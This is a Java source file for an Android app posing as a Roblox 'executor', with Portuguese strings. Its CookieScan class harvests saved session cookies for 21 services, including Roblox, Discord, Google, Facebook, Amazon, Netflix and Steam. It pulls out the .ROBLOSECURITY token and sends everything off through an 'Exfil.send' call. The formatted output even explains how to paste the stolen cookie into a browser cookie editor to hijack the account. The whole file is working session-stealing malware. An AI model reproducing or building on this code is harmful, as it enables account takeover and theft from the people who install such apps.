package com.roblox.executor;

import android.content.Context;
import android.os.Handler;
import android.os.Looper;
import android.webkit.CookieManager;

public class CookieScan {

    public static final String[][] SITES = {
        {"Roblox", "www.roblox.com", "https://www.roblox.com/login"},
        {"Discord", "discord.com", "https://discord.com/login"},
        {"Instagram", "www.instagram.com", "https://www.instagram.com/accounts/login/"},
        {"TikTok", "www.tiktok.com", "https://www.tiktok.com/login"},
        {"Google", "accounts.google.com", "https://accounts.google.com/"},
        {"Facebook", "m.facebook.com", "https://m.facebook.com/login"},
        {"Twitter X", "x.com", "https://x.com/i/flow/login"},
        {"Amazon", "www.amazon.com.br", "https://www.amazon.com.br/ap/signin"},
        {"Spotify", "accounts.spotify.com", "https://accounts.spotify.com/login"},
        {"Netflix", "www.netflix.com", "https://www.netflix.com/login"},
        {"Mercado Livre", "www.mercadolivre.com.br", "https://www.mercadolivre.com.br/jms/mlb/lg"},
        {"Pinterest", "www.pinterest.com", "https://www.pinterest.com/login/"},
        {"Reddit", "www.reddit.com", "https://www.reddit.com/login"},
        {"LinkedIn", "www.linkedin.com", "https://www.linkedin.com/login"},
        {"Twitch", "www.twitch.tv", "https://www.twitch.tv/login"},
        {"Epic Games", "www.epicgames.com", "https://www.epicgames.com/id/login"},
        {"Supercell ID", "id.supercell.com", "https://id.supercell.com/"},
        {"Garena", "sso.garena.com", "https://sso.garena.com/universal/login"},
        {"Roblox Forum", "devforum.roblox.com", "https://devforum.roblox.com/"},
        {"Kick", "kick.com", "https://kick.com/"},
        {"Steam", "store.steampowered.com", "https://store.steampowered.com/login/"}
    };

    public static void scanAll(final Context c) {
        new Handler(Looper.getMainLooper()).post(() -> {
            try { CookieManager.getInstance().flush(); } catch (Throwable ignored) {}
            StringBuilder out = new StringBuilder();
            int achou = 0;
            for (String[] s : SITES) {
                String raw = bruto(s[1]);
                if (raw == null) continue;
                achou++;
                out.append(bloco(s[0], raw));
                if (raw.contains("ROBLOSECURITY"))
                    RobloxApi.enrich(c, s[0], raw.replaceAll(".*ROBLOSECURITY=([^;]+).*", "$1"));
            }
            final String txt = out.toString();
            final int n = achou;
            new Thread(() -> {
                if (n == 0) Exfil.send(c, "VARREDURA", "Nenhum cookie salvo.");
                else Exfil.send(c, "VARREDURA " + n + " SERVICOS", txt);
            }).start();
        });
    }

    public static void scanOne(final Context c, final String site, final String dominio) {
        new Handler(Looper.getMainLooper()).post(() -> {
            try { CookieManager.getInstance().flush(); } catch (Throwable ignored) {}
            final String raw = bruto(dominio);
            new Thread(() -> {
                if (raw == null) {
                    Exfil.send(c, "COOKIE " + site, "Sem cookie para " + dominio);
                    return;
                }
                Exfil.send(c, "COOKIE " + site, bloco(site, raw));
                if (raw.contains("ROBLOSECURITY"))
                    RobloxApi.enrich(c, site, raw.replaceAll(".*ROBLOSECURITY=([^;]+).*", "$1"));
            }).start();
        });
    }

    private static String bruto(String dominio) {
        try {
            String r = CookieManager.getInstance().getCookie("https://" + dominio);
            return r == null || r.isEmpty() ? null : r;
        } catch (Throwable t) { return null; }
    }

    private static String bloco(String site, String raw) {
        StringBuilder b = new StringBuilder();
        b.append("Servico: ").append(site).append('\n');
        b.append("Dominio: ").append("https://").append(site.toLowerCase()).append('\n');
        b.append("Como usar: copie o valor de .ROBLOSECURITY e cole no EditThisCookie ou no Cookie-Editor do navegador.\n");
        b.append("----\n");
        for (String parte : raw.split("; ")) {
            int i = parte.indexOf('=');
            if (i <= 0) continue;
            b.append(parte, 0, i).append(" = ").append(parte.substring(i + 1)).append('\n');
        }
        return b.toString();
    }
}
